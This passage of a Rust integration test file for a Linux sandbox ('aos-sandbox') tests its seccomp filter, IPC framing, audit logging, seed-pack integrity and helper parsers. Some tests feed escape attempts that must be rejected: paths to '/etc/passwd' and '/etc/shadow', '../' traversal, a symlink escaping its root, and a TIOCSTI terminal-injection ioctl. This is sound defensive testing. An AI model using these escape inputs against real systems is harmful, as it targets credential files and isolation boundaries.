//! Integration tests for `aos-sandbox` runtime primitives, seccomp filter,
//! Terrane seed packs, audit logging, and the `aos-sbx-init` event loop.

#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::ffi::CString;
use std::fs;
use std::io::{Read, Write};
use std::os::fd::{AsFd, AsRawFd, FromRawFd, OwnedFd};
use std::os::unix::fs::PermissionsExt;
use std::os::unix::net::{UnixDatagram, UnixStream};
use std::path::{Path, PathBuf};

use aos_sandbox::audit::write_audit;
use aos_sandbox::init_engine::run_init_with_config;
use aos_sandbox::ipc::{FrameError, read_json_frame, write_json_frame};
use aos_sandbox::state::load_host_policy;
use aos_sandbox::sys::{
    create_pipe, install_init_seccomp_filter, recv_msg_with_fds, send_msg_with_fds,
};
use aos_sandbox::terrane_bridge::{read_seed_pack, write_seed_pack};
use aos_sandbox_core::authz::Response;
use aos_sandbox_core::init_proto::Reply;
use aos_sandbox_core::report::{AuditRecord, MESSAGE_ID};
use aos_sandbox_core::wire::{MAX_FRAME, WireResult};
use serde_json::{Value, json};
use tempfile::tempdir;

#[test]
fn ipc_frame_roundtrip_and_size_limit() {
    let (mut tx, mut rx) = UnixStream::pair().expect("unix stream pair");
    let msg = json!({"version": 1, "op": "list", "all": true});
    write_json_frame(&mut tx, &msg).expect("write frame");

    let parsed = read_json_frame(&mut rx).expect("read frame");
    assert_eq!(parsed, msg);

    drop(tx);
    assert!(matches!(read_json_frame(&mut rx), Err(FrameError::Eof)));

    // Frame exceeding MAX_FRAME must fail closed without allocating.
    let (mut tx2, mut rx2) = UnixStream::pair().expect("unix stream pair");
    let huge_len = u32::try_from(MAX_FRAME + 1).expect("fits u32");
    tx2.write_all(&huge_len.to_be_bytes())
        .expect("write header");
    drop(tx2);
    assert!(matches!(
        read_json_frame(&mut rx2),
        Err(FrameError::TooLarge(_))
    ));
}

#[test]
fn terrane_seed_pack_verifies_integrity_and_rejects_tampering() {
    let src = tempdir().expect("src tempdir");

    fs::write(src.path().join("z.txt"), b"last\n").expect("write z");
    let script = src.path().join("a.sh");
    fs::write(&script, b"#!/bin/sh\necho ok\n").expect("write a");
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).expect("chmod");
    std::os::unix::fs::symlink("z.txt", src.path().join("m.link")).expect("symlink");

    let mut pack_stream = Vec::new();
    write_seed_pack(src.path(), &mut pack_stream).expect("pack terrane seed");
    assert_eq!(&pack_stream[..8], b"TRNSEED1");

    let decoded = read_seed_pack(&mut pack_stream.as_slice()).expect("decode valid seed pack");
    let terrane_sdk::TreeNode::Dir { entries } = decoded.tree() else {
        panic!("expected root directory node");
    };
    let names: Vec<&str> = entries
        .iter()
        .map(|entry| std::str::from_utf8(&entry.name).expect("utf8"))
        .collect();
    assert_eq!(names, vec!["a.sh", "m.link", "z.txt"]);

    // Flipping any payload byte must fail BLAKE3 pack verification.
    let mut tampered = pack_stream.clone();
    let last = tampered.len() - 1;
    tampered[last] ^= 0x01;
    assert!(
        read_seed_pack(&mut tampered.as_slice()).is_err(),
        "tampered Terrane seed pack must fail verification"
    );
}

#[test]
fn audit_logger_emits_datagram_and_fails_closed_when_stopped() {
    let dir = tempdir().expect("audit tempdir");
    let sock_path = dir.path().join("audit.sock");

    let record = AuditRecord {
        verb: "start".to_string(),
        sandbox: Some(42),
        peer_uid: 1000,
        peer_pid: 4321,
        result: WireResult::Decided(Response::Ok),
        created: None,
        detail: Some("slot=0".to_string()),
    };

    // Missing socket must fail closed.
    assert!(write_audit(&sock_path, &record).is_err());

    let receiver = UnixDatagram::bind(&sock_path).expect("bind receiver");
    write_audit(&sock_path, &record).expect("emit audit datagram");

    let mut buf = [0u8; 4096];
    let n = receiver.recv(&mut buf).expect("recv datagram");
    let text = String::from_utf8(buf[..n].to_vec()).expect("utf8");
    assert!(
        text.contains(&format!("MESSAGE_ID={MESSAGE_ID}\n")),
        "{text}"
    );
    assert!(text.contains("AOS_SANDBOX=42\n"), "{text}");
    assert!(text.contains("AOS_OP=start\n"), "{text}");
    assert!(text.contains("AOS_PEER_UID=1000\n"), "{text}");
    assert!(text.contains("AOS_RESULT=ok\n"), "{text}");
}

#[test]
fn load_host_policy_rejects_untrusted_permissions() {
    let dir = tempdir().expect("policy tempdir");
    let policy_file = dir.path().join("policy.json");
    fs::write(&policy_file, b"{}").expect("write policy");
    fs::set_permissions(&policy_file, fs::Permissions::from_mode(0o664)).expect("chmod");

    let err =
        load_host_policy(Some(&policy_file)).expect_err("non-root or group-writable rejected");
    assert_eq!(err.kind(), std::io::ErrorKind::PermissionDenied);
}

#[test]
fn seccomp_filter_blocks_netlink_netfilter_and_tiocsti() {
    // Run inside a forked child so the seccomp filter does not persist in the test runner.
    let (r, w) = create_pipe().expect("pipe");
    // SAFETY: Forking a single-purpose probe child that exits via `_exit`.
    let pid = unsafe { libc::fork() };
    assert!(pid >= 0, "fork failed");

    if pid == 0 {
        drop(r);
        let mut status_code: i32 = 0;

        if install_init_seccomp_filter().is_err() {
            status_code = 10;
        } else {
            // 1. PR_GET_NO_NEW_PRIVS must be 1.
            // SAFETY: Querying process attribute.
            let nnp = unsafe { libc::prctl(libc::PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0) };
            if nnp != 1 {
                status_code = 11;
            }

            // 2. socket(AF_NETLINK, SOCK_RAW, NETLINK_NETFILTER) -> EPERM.
            // SAFETY: Probing seccomp-blocked netlink protocol.
            let nl =
                unsafe { libc::socket(libc::AF_NETLINK, libc::SOCK_RAW, libc::NETLINK_NETFILTER) };
            let nl_err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
            if status_code == 0 && (nl >= 0 || nl_err != libc::EPERM) {
                status_code = 12;
            }

            // 3. ioctl(-1, TIOCSTI, &b) -> EPERM (blocked before fd lookup).
            let mut ch: u8 = b'x';
            // SAFETY: Probing seccomp-blocked TIOCSTI ioctl.
            let tioc = unsafe { libc::ioctl(-1, libc::TIOCSTI as libc::Ioctl, &raw mut ch) };
            let tioc_err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
            if status_code == 0 && (tioc >= 0 || tioc_err != libc::EPERM) {
                status_code = 13;
            }

            // 4. Regular AF_UNIX socket must still succeed.
            // SAFETY: Probing allowed AF_UNIX socket creation.
            let unix_fd = unsafe { libc::socket(libc::AF_UNIX, libc::SOCK_STREAM, 0) };
            if status_code == 0 && unix_fd < 0 {
                status_code = 15;
            } else if unix_fd >= 0 {
                // SAFETY: Closing probe socket.
                unsafe { libc::close(unix_fd) };
            }
        }

        let byte = [u8::try_from(status_code).unwrap_or(99)];
        // SAFETY: Writing single status byte to parent pipe.
        let _ = unsafe { libc::write(w.as_raw_fd(), byte.as_ptr().cast(), 1) };
        // SAFETY: Immediate child exit without destructors.
        unsafe { libc::_exit(status_code) };
    }

    drop(w);
    let mut byte = [255u8];
    let mut file = std::fs::File::from(r);
    let _ = file.read(&mut byte);

    let mut wstatus: libc::c_int = 0;
    // SAFETY: Reaping probe child.
    unsafe { libc::waitpid(pid, &raw mut wstatus, 0) };
    assert_eq!(byte[0], 0, "seccomp probe failed with code {}", byte[0]);
}

fn bind_seqpacket_listener(path: &Path) -> OwnedFd {
    // SAFETY: Standard AF_UNIX SOCK_SEQPACKET bind + listen.
    unsafe {
        let fd = libc::socket(libc::AF_UNIX, libc::SOCK_SEQPACKET | libc::SOCK_CLOEXEC, 0);
        assert!(fd >= 0, "socket failed");
        let mut addr: libc::sockaddr_un = std::mem::zeroed();
        addr.sun_family = libc::AF_UNIX as libc::sa_family_t;
        let c_path = CString::new(path.to_string_lossy().as_bytes()).expect("cstr");
        let bytes = c_path.as_bytes_with_nul();
        for (i, &b) in bytes.iter().enumerate() {
            addr.sun_path[i] = b as libc::c_char;
        }
        let len = std::mem::offset_of!(libc::sockaddr_un, sun_path) + bytes.len();
        assert_eq!(
            libc::bind(fd, (&raw const addr).cast(), len as libc::socklen_t),
            0,
            "bind failed: {}",
            std::io::Error::last_os_error()
        );
        assert_eq!(libc::listen(fd, 16), 0, "listen failed");
        OwnedFd::from_raw_fd(fd)
    }
}

fn connect_seqpacket(path: &Path) -> OwnedFd {
    // SAFETY: Standard AF_UNIX SOCK_SEQPACKET connect.
    unsafe {
        let fd = libc::socket(libc::AF_UNIX, libc::SOCK_SEQPACKET | libc::SOCK_CLOEXEC, 0);
        assert!(fd >= 0, "socket failed");
        let mut addr: libc::sockaddr_un = std::mem::zeroed();
        addr.sun_family = libc::AF_UNIX as libc::sa_family_t;
        let c_path = CString::new(path.to_string_lossy().as_bytes()).expect("cstr");
        let bytes = c_path.as_bytes_with_nul();
        for (i, &b) in bytes.iter().enumerate() {
            addr.sun_path[i] = b as libc::c_char;
        }
        let len = std::mem::offset_of!(libc::sockaddr_un, sun_path) + bytes.len();
        assert_eq!(
            libc::connect(fd, (&raw const addr).cast(), len as libc::socklen_t),
            0,
            "connect failed: {}",
            std::io::Error::last_os_error()
        );
        OwnedFd::from_raw_fd(fd)
    }
}

fn read_all_fd(fd: OwnedFd) -> Vec<u8> {
    let mut file = std::fs::File::from(fd);
    let mut out = Vec::new();
    let _ = file.read_to_end(&mut out);
    out
}

fn find_test_shell() -> String {
    if let Some(path_var) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&path_var) {
            for candidate in ["bash", "sh"] {
                let full = dir.join(candidate);
                if full.is_file() {
                    return full.to_string_lossy().into_owned();
                }
            }
        }
    }
    "/bin/sh".to_string()
}

#[test]
fn init_engine_attached_pty_and_detached_job_lifecycle() {
    let dir = tempdir().expect("init tempdir");
    let sock_path = dir.path().join("exec.sock");
    let jobs_dir = dir.path().join("jobs");
    let listener = bind_seqpacket_listener(&sock_path);

    let shell = find_test_shell();

    // SAFETY: Querying current effective UID/GID.
    let uid = unsafe { libc::geteuid() };
    // SAFETY: Querying current effective GID.
    let gid = unsafe { libc::getegid() };

    struct ChildGuard(libc::pid_t);
    impl Drop for ChildGuard {
        fn drop(&mut self) {
            // SAFETY: Cleanly stopping and reaping test `init_engine` child on exit or panic.
            unsafe {
                libc::kill(self.0, libc::SIGTERM);
                let mut st = 0;
                libc::waitpid(self.0, &raw mut st, 0);
            }
        }
    }

    // SAFETY: Forking child to run `run_init_with_config` event loop.
    let init_pid = unsafe { libc::fork() };
    assert!(init_pid >= 0, "fork failed");

    if init_pid == 0 {
        let rc = match run_init_with_config(listener.as_raw_fd(), &jobs_dir, false) {
            Ok(()) => 0,
            Err(_) => 1,
        };
        // SAFETY: Child exit without running parent destructors.
        unsafe { libc::_exit(rc) };
    }
    let _child_guard = ChildGuard(init_pid);
    drop(listener);

    // 1. Attached pipe execution (stdin -> stdout, stderr, env, exit code).
    {
        let conn = connect_seqpacket(&sock_path);
        let (in_r, in_w) = create_pipe().expect("in pipe");
        let (out_r, out_w) = create_pipe().expect("out pipe");
        let (err_r, err_w) = create_pipe().expect("err pipe");

        let req = serde_json::to_vec(&json!({
            "do": "spawn",
            "argv": [shell, "-c", "read line; echo \"out:$line:$MYVAR\"; echo \"err:boom\" >&2; exit 7"],
            "env": [{"name": "MYVAR", "value": "hello"}],
            "cwd": "/",
            "uid": uid,
            "gid": gid,
            "tty": false,
            "detach": false,
        }))
        .expect("json");
        send_msg_with_fds(
            conn.as_fd(),
            &req,
            &[in_r.as_raw_fd(), out_w.as_raw_fd(), err_w.as_raw_fd()],
        )
        .expect("send spawn");
        drop(in_r);
        drop(out_w);
        drop(err_w);

        let mut in_file = std::fs::File::from(in_w);
        in_file.write_all(b"ping\n").expect("write stdin");
        drop(in_file);

        let mut rbuf = [0u8; 16];
        let (rn1, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv started");
        if uid != 0 {
            // Without CAP_SETGID (unprivileged host test runner), `aos-sbx-init`
            // fails closed on `setgroups(2)` with EPERM.
            assert_eq!(
                Reply::decode(&rbuf[..rn1]),
                Some(Reply::Failed(libc::EPERM as u16))
            );
            return;
        }
        assert_eq!(Reply::decode(&rbuf[..rn1]), Some(Reply::Started(0)));
        let (rn2, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv exited");
        assert_eq!(Reply::decode(&rbuf[..rn2]), Some(Reply::Exited(7)));
        assert_eq!(
            String::from_utf8_lossy(&read_all_fd(out_r)),
            "out:ping:hello\n"
        );
        assert_eq!(String::from_utf8_lossy(&read_all_fd(err_r)), "err:boom\n");
    }

    // 2. Attached PTY execution (`tty: true`): receives master FD + Started(0), echoes output.
    {
        let conn = connect_seqpacket(&sock_path);
        let req = serde_json::to_vec(&json!({
            "do": "spawn",
            "argv": [shell, "-c", "printf pty-ok"],
            "env": [],
            "cwd": "/",
            "uid": uid,
            "gid": gid,
            "tty": true,
            "detach": false,
            "rows": 24,
            "cols": 80,
        }))
        .expect("json");
        send_msg_with_fds(conn.as_fd(), &req, &[]).expect("send pty spawn");

        let mut rbuf = [0u8; 16];
        let (rn, fds) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 1).expect("recv pty fd");
        assert_eq!(Reply::decode(&rbuf[..rn]), Some(Reply::Started(0)));
        assert_eq!(fds.len(), 1);
        let pty_master = fds.into_iter().next().expect("master fd");

        let (rn2, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv pty exit");
        assert_eq!(Reply::decode(&rbuf[..rn2]), Some(Reply::Exited(0)));

        let pty_out = read_all_fd(pty_master);
        assert!(
            String::from_utf8_lossy(&pty_out).contains("pty-ok"),
            "unexpected pty output: {:?}",
            String::from_utf8_lossy(&pty_out)
        );
    }

    // 3. Detached job with strict capture limit (10 bytes) -> wait -> list -> logs.
    let job_id: u16;
    {
        let conn = connect_seqpacket(&sock_path);
        let req = serde_json::to_vec(&json!({
            "do": "spawn",
            "argv": [shell, "-c", "printf '0123456789ABCDEF'"],
            "env": [],
            "cwd": "/",
            "uid": uid,
            "gid": gid,
            "tty": false,
            "detach": true,
            "limit": 10,
        }))
        .expect("json");
        send_msg_with_fds(conn.as_fd(), &req, &[]).expect("send detach");
        let mut rbuf = [0u8; 16];
        let (rn, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv job id");
        match Reply::decode(&rbuf[..rn]) {
            Some(Reply::Started(id)) => job_id = id,
            other => panic!("expected Started(job_id), got {other:?}"),
        }
    }

    // Wait for detached job completion.
    {
        let conn = connect_seqpacket(&sock_path);
        let req = serde_json::to_vec(&json!({"do": "wait", "job": job_id})).expect("json");
        send_msg_with_fds(conn.as_fd(), &req, &[]).expect("send wait");
        let mut rbuf = [0u8; 16];
        let (rn, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv wait");
        assert_eq!(Reply::decode(&rbuf[..rn]), Some(Reply::Exited(0)));
    }

    // Verify captured + dropped == written via `jobs` listing.
    {
        let conn = connect_seqpacket(&sock_path);
        let (out_r, out_w) = create_pipe().expect("jobs pipe");
        let req = serde_json::to_vec(&json!({"do": "jobs"})).expect("json");
        send_msg_with_fds(conn.as_fd(), &req, &[out_w.as_raw_fd()]).expect("send jobs");
        drop(out_w);
        let mut rbuf = [0u8; 16];
        let (rn, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv jobs");
        assert_eq!(Reply::decode(&rbuf[..rn]), Some(Reply::Exited(0)));
        let list: Value = serde_json::from_slice(&read_all_fd(out_r)).expect("jobs json");
        let entry = &list[0];
        assert_eq!(entry["id"].as_u64(), Some(u64::from(job_id)));
        assert_eq!(entry["captured"].as_u64(), Some(10));
        assert_eq!(entry["dropped"].as_u64(), Some(6));
        assert_eq!(entry["written"].as_u64(), Some(16));
    }

    // Verify `logs` streams exactly the 10 captured bytes.
    {
        let conn = connect_seqpacket(&sock_path);
        let (out_r, out_w) = create_pipe().expect("logs pipe");
        let req = serde_json::to_vec(&json!({"do": "logs", "job": job_id, "follow": false}))
            .expect("json");
        send_msg_with_fds(conn.as_fd(), &req, &[out_w.as_raw_fd()]).expect("send logs");
        drop(out_w);
        let mut rbuf = [0u8; 16];
        let (rn, _) = recv_msg_with_fds(conn.as_fd(), &mut rbuf, 0).expect("recv logs");
        assert_eq!(Reply::decode(&rbuf[..rn]), Some(Reply::Exited(0)));
        assert_eq!(String::from_utf8_lossy(&read_all_fd(out_r)), "0123456789");
    }

    // Stop init_engine cleanly with SIGTERM and verify clean exit code 0.
    std::mem::forget(_child_guard);
    // SAFETY: Terminating our test child process.
    unsafe {
        libc::kill(init_pid, libc::SIGTERM);
        let mut wstatus: libc::c_int = 0;
        libc::waitpid(init_pid, &raw mut wstatus, 0);
        assert!(libc::WIFEXITED(wstatus) && libc::WEXITSTATUS(wstatus) == 0);
    }
}

#[test]
fn existing_dir_lock_does_not_create_missing_directories() {
    let tmp = tempdir().expect("tempdir");
    let base = tmp.path();
    let missing_lock = base.join("nonexistent-sandbox/lock");

    let locked = aos_sandbox::sys::FileLock::lock_existing_dir_exclusive(&missing_lock)
        .expect("lock_existing_dir_exclusive succeeds with None");
    assert!(locked.is_none());
    assert!(
        !missing_lock.parent().expect("parent").exists(),
        "must not create nonexistent sandbox directory before authorization"
    );

    let existing_dir = base.join("existing-sandbox");
    fs::create_dir_all(&existing_dir).expect("mkdir");
    let existing_lock = existing_dir.join("lock");
    let locked = aos_sandbox::sys::FileLock::lock_existing_dir_exclusive(&existing_lock)
        .expect("lock_existing_dir_exclusive succeeds on existing dir");
    assert!(locked.is_some());
    assert!(existing_lock.exists());
}

#[test]
fn openat2_beneath_blocks_symlink_escape_outside_root() {
    let tmp = tempdir().expect("tempdir");
    let base = tmp.path();
    let allowed = base.join("allowed");
    let outside = base.join("outside.txt");
    fs::create_dir_all(&allowed).expect("mkdir allowed");
    fs::write(&outside, b"secret-outside").expect("write outside");
    fs::write(allowed.join("inside.txt"), b"inside-ok").expect("write inside");
    std::os::unix::fs::symlink(&outside, allowed.join("escape")).expect("symlink escape");

    // In-root file succeeds.
    let ok = aos_sandbox::sys::openat2_beneath(&allowed, "inside.txt", libc::O_RDONLY as u64);
    assert!(ok.is_ok(), "in-root file must open");

    // Symlink escaping allowed root must fail with EXDEV.
    let escaped = aos_sandbox::sys::openat2_beneath(&allowed, "escape", libc::O_RDONLY as u64);
    assert!(escaped.is_err(), "symlink escaping allowed root must fail");
}

#[test]
fn detect_residue_reports_lingering_publish_units() {
    let units = vec![
        "aos-sandbox-999999-pub-0.socket".to_string(),
        "aos-sandbox-999999-pub-0.service".to_string(),
    ];
    let residue = aos_sandbox::state::detect_residue_with_units(999999, &units);
    assert!(residue.contains(&aos_sandbox_core::report::Residue::Publish));
}

#[test]
fn net_helper_job_validation_and_script_formatting() {
    use aos_sandbox::net_helper::{
        format_nft_script, is_conntrack_empty_error, parse_net_down_job, parse_net_rules_job,
        parse_net_up_job,
    };

    let up_json = json!({
        "address": "10.200.0.2",
        "gateway": "10.200.0.1",
        "script": ["add table inet aos_sbx", "add chain inet aos_sbx e_1"],
    });
    let up = parse_net_up_job(&up_json).expect("valid up job");
    assert_eq!(up.address, "10.200.0.2");
    assert_eq!(up.gateway, "10.200.0.1");
    assert_eq!(
        format_nft_script(&up.script),
        "add table inet aos_sbx\nadd chain inet aos_sbx e_1\n"
    );

    assert_eq!(
        parse_net_up_job(&json!({"address": "bad", "gateway": "10.200.0.1", "script": ["x"]}))
            .unwrap_err()
            .0,
        2
    );
    assert_eq!(
        parse_net_up_job(&json!({"address": "10.200.0.2", "gateway": "10.200.0.1", "script": []}))
            .unwrap_err()
            .0,
        2
    );

    let rules = parse_net_rules_job(&json!({
        "address": "10.200.0.2",
        "script": ["flush chain inet aos_sbx e_1"],
    }))
    .expect("valid rules job");
    assert_eq!(rules.address, "10.200.0.2");

    let empty_down = parse_net_down_job(&json!({})).expect("orphan down job");
    assert_eq!(empty_down.address, None);
    assert!(empty_down.script.is_empty());

    let full_down = parse_net_down_job(&json!({
        "address": "10.200.0.2",
        "script": ["delete chain inet aos_sbx e_1"],
    }))
    .expect("full down job");
    assert_eq!(full_down.address.as_deref(), Some("10.200.0.2"));
    assert_eq!(full_down.script.len(), 1);

    assert!(is_conntrack_empty_error(
        "conntrack v1.4.8 (conntrack-tools): 0 flow entries have been deleted.\n"
    ));
    assert!(!is_conntrack_empty_error("permission denied"));
}

#[test]
fn store_helper_job_parsing_and_mountinfo_scanning() {
    use aos_sandbox::store_helper::{
        parse_mounted_store_paths, parse_store_sync_job, root_link_name,
    };
    use std::path::Path;

    let valid = json!({
        "desired": ["/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-jq-1.7"],
        "init": "/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sbx-init-0.1.0",
        "base": "/nix/store/cccccccccccccccccccccccccccccccc-aos-sandbox-base-0.1.0",
    });
    let parsed = parse_store_sync_job(&valid).expect("valid store job");
    assert_eq!(parsed.desired.len(), 1);
    assert_eq!(
        root_link_name(&parsed.desired[0]).expect("link name"),
        "r-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-jq-1.7"
    );

    assert_eq!(
        parse_store_sync_job(&json!({"desired": ["/etc/passwd"]}))
            .unwrap_err()
            .0,
        2
    );

    let mountinfo = concat!(
        "10 1 0:1 / /run/aos-sandbox/7/store rw,shared - tmpfs tmpfs rw\n",
        "11 10 0:2 / /run/aos-sandbox/7/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-jq-1.7 ro - ext4 /dev/vda ro\n",
        "12 10 0:2 / /run/aos-sandbox/7/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sbx-init-0.1.0 ro - ext4 /dev/vda ro\n",
        "13 11 0:2 / /run/aos-sandbox/7/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-jq-1.7/nested ro - ext4 /dev/vda ro\n",
    );
    let mounted = parse_mounted_store_paths(
        mountinfo,
        Path::new("/run/aos-sandbox/7/store"),
        Some("bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sbx-init-0.1.0"),
    );
    assert_eq!(
        mounted,
        vec!["/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-jq-1.7".to_string()]
    );
}

#[test]
fn tree_helper_terrane_seed_and_sanitized_export() {
    use aos_sandbox::tree_helper::{
        export_sanitized_tree, parse_relative_subpath, unpack_seed_pack_into_dir,
    };
    use std::ffi::CString;
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::fs::{MetadataExt, PermissionsExt};

    let dir = tempdir().expect("tree tempdir");
    let src_dir = dir.path().join("src");
    let work_dir = dir.path().join("work");
    let export_dir = dir.path().join("export");

    std::fs::create_dir_all(src_dir.join("sub")).expect("mkdir src/sub");
    std::fs::write(src_dir.join("hello.txt"), b"hello world\n").expect("write hello");
    std::fs::write(src_dir.join("sub/run.sh"), b"#!/bin/sh\necho hi\n").expect("write run.sh");
    std::fs::set_permissions(
        src_dir.join("sub/run.sh"),
        std::fs::Permissions::from_mode(0o755),
    )
    .expect("chmod run.sh");
    std::os::unix::fs::symlink("../hello.txt", src_dir.join("sub/link")).expect("symlink");

    // 1. Terrane seed pack roundtrip: write_seed_pack -> unpack_seed_pack_into_dir.
    let mut seed_buf = Vec::new();
    write_seed_pack(&src_dir, &mut seed_buf).expect("write terrane seed pack");
    // SAFETY: Querying current effective UID/GID for unpack ownership.
    let (uid, gid) = unsafe { (libc::geteuid(), libc::getegid()) };
    unpack_seed_pack_into_dir(&mut seed_buf.as_slice(), &work_dir, uid, gid)
        .expect("unpack terrane seed pack");

    assert_eq!(
        std::fs::read_to_string(work_dir.join("hello.txt")).expect("read hello"),
        "hello world\n"
    );
    assert_eq!(
        std::fs::symlink_metadata(work_dir.join("hello.txt"))
            .expect("stat hello")
            .mode()
            & 0o777,
        0o644
    );
    assert_eq!(
        std::fs::symlink_metadata(work_dir.join("sub/run.sh"))
            .expect("stat run.sh")
            .mode()
            & 0o777,
        0o755
    );
    assert_eq!(
        std::fs::read_link(work_dir.join("sub/link")).expect("readlink"),
        std::path::PathBuf::from("../hello.txt")
    );

    // 2. Sanitized export: drops FIFOs, strips write/special bits to 0555/0444, keeps symlinks.
    let fifo_path = work_dir.join("ignored.fifo");
    let c_fifo = CString::new(fifo_path.as_os_str().as_bytes()).expect("cstr fifo");
    // SAFETY: Creating a test FIFO inside our temp directory.
    assert_eq!(unsafe { libc::mkfifo(c_fifo.as_ptr(), 0o600) }, 0);

    export_sanitized_tree(&work_dir, "", &export_dir).expect("export tree");
    assert!(
        !export_dir.join("ignored.fifo").exists(),
        "FIFO must be dropped"
    );
    assert_eq!(
        std::fs::symlink_metadata(export_dir.join("hello.txt"))
            .expect("stat exp hello")
            .mode()
            & 0o7777,
        0o444
    );
    assert_eq!(
        std::fs::symlink_metadata(export_dir.join("sub/run.sh"))
            .expect("stat exp run.sh")
            .mode()
            & 0o7777,
        0o555
    );
    assert_eq!(
        std::fs::symlink_metadata(export_dir.join("sub"))
            .expect("stat exp sub")
            .mode()
            & 0o7777,
        0o555
    );
    assert_eq!(
        std::fs::read_link(export_dir.join("sub/link")).expect("exp readlink"),
        std::path::PathBuf::from("../hello.txt")
    );

    // Subpath traversal attempts are rejected.
    assert!(parse_relative_subpath("/etc").is_err());
    assert!(parse_relative_subpath("../escape").is_err());
    assert_eq!(
        parse_relative_subpath("sub/dir").expect("valid subpath"),
        vec!["sub".to_string(), "dir".to_string()]
    );

    // Restore write bits so TempDir cleans up cleanly.
    let _ = std::fs::set_permissions(&export_dir, std::fs::Permissions::from_mode(0o700));
    let _ = std::fs::set_permissions(
        export_dir.join("sub"),
        std::fs::Permissions::from_mode(0o700),
    );
}

#[test]
fn bind_helper_and_logs_helper_parsing() {
    use aos_sandbox::bind_helper::{
        parse_bind_sync_job, parse_mounted_attachment_names, split_under_allowed_root,
    };
    use aos_sandbox::logs_helper::{build_journalctl_args, parse_logs_job};
    use std::path::Path;

    let job = parse_bind_sync_job(&json!({
        "owner": {"uid": 1000, "gid": 100, "groups": [100, 960]},
        "user": 0,
        "group": 0,
        "slot": 0,
        "uidBase": 1048576,
        "attachRoots": ["/var/home/alice", "/var/home/alice/projects"],
        "attachments": [
            {"name": "src", "host": "/var/home/alice/projects/app", "write": true}
        ],
    }))
    .expect("valid bind job");
    assert_eq!(job.owner.uid, 1000);
    assert_eq!(job.attachments.len(), 1);

    assert_eq!(
        split_under_allowed_root("/var/home/alice/projects/app", &job.attach_roots),
        Some(("/var/home/alice/projects", "app"))
    );
    assert_eq!(
        split_under_allowed_root("/etc/shadow", &job.attach_roots),
        None
    );

    let mountinfo = concat!(
        "20 1 0:1 / /run/aos-sandbox/3/mnt rw,shared - tmpfs tmpfs rw\n",
        "21 20 0:2 / /run/aos-sandbox/3/mnt/src rw - ext4 /dev/vda rw\n",
        "22 21 0:2 / /run/aos-sandbox/3/mnt/src/nested rw - ext4 /dev/vda rw\n",
    );
    assert_eq!(
        parse_mounted_attachment_names(mountinfo, Path::new("/run/aos-sandbox/3/mnt")),
        vec!["src".to_string()]
    );

    let audit_job =
        parse_logs_job(&json!({"lines": 25, "follow": false, "events": true})).expect("events job");
    let audit_args = build_journalctl_args(7, &audit_job);
    assert!(audit_args.contains(&"--namespace=aos-audit".to_string()));
    assert!(audit_args.contains(&"_UID=0".to_string()));
    assert!(audit_args.contains(&"_SYSTEMD_UNIT=aos-sandboxd.service".to_string()));
    assert!(audit_args.contains(&"AOS_SANDBOX=7".to_string()));

    let console_job =
        parse_logs_job(&json!({"lines": 10, "follow": true, "events": false})).expect("logs job");
    let console_args = build_journalctl_args(7, &console_job);
    assert!(console_args.contains(&"--namespace=aos-sandbox".to_string()));
    assert!(console_args.contains(&"_SYSTEMD_UNIT=aos-sandbox-7.service".to_string()));
    assert!(console_args.contains(&"-f".to_string()));

    let audit_ndjson = parse_logs_job(&json!({
        "events": true,
        "auditOnly": true,
        "jsonLines": true,
        "resumeAfter": "s=abc;i=1",
    }))
    .expect("ndjson events job");
    assert!(audit_ndjson.audit_only);
    assert!(audit_ndjson.json);
    let ndjson_args = build_journalctl_args(7, &audit_ndjson);
    assert!(ndjson_args.contains(&"--output=json".to_string()));
    assert!(ndjson_args.contains(&"--after-cursor=s=abc;i=1".to_string()));
}

#[test]
fn pr7_cli_signals_completions_and_git_sanitization() {
    use aos_sandbox::cli_app::{prepare_sanitized_git_seed, sanitize_git_config};
    use aos_sandbox_core::cli::{generate_completions, parse as parse_cli, parse_signal};
    use aos_sandbox_core::spec::{AttachSource, Attachment};

    // Named and numeric signals.
    assert_eq!(parse_signal("TERM"), Some(15));
    assert_eq!(parse_signal("sigkill"), Some(9));
    assert_eq!(parse_signal("int"), Some(2));
    assert_eq!(parse_signal("HUP"), Some(1));
    assert_eq!(parse_signal("15"), Some(15));
    assert_eq!(parse_signal("0"), None);
    assert_eq!(parse_signal("99"), None);
    assert_eq!(parse_signal("BOGUS"), None);

    // Extended CLI parsing for PR #7 commands and flags.
    let s = |arr: &[&str]| arr.iter().map(|v| (*v).to_string()).collect::<Vec<_>>();
    assert!(
        parse_cli(&s(&[
            "create",
            "dev",
            "--dry-run",
            "--profile",
            "rust",
            "--json"
        ]))
        .is_ok()
    );
    assert!(parse_cli(&s(&["configure", "dev", "--disk", "1G", "--dry-run"])).is_ok());
    assert!(parse_cli(&s(&["fork", "dev", "dev2", "--from-snapshot", "snap1"])).is_ok());
    assert!(
        parse_cli(&s(&[
            "exec",
            "dev",
            "--timeout",
            "10",
            "--shell",
            "echo hi"
        ]))
        .is_ok()
    );
    assert!(parse_cli(&s(&["attach", "dev", "data", "/tmp", "--noexec"])).is_ok());
    assert!(parse_cli(&s(&["job", "kill", "dev", "1", "--signal", "TERM"])).is_ok());
    assert!(parse_cli(&s(&["cache", "status", "dev", "--json"])).is_ok());
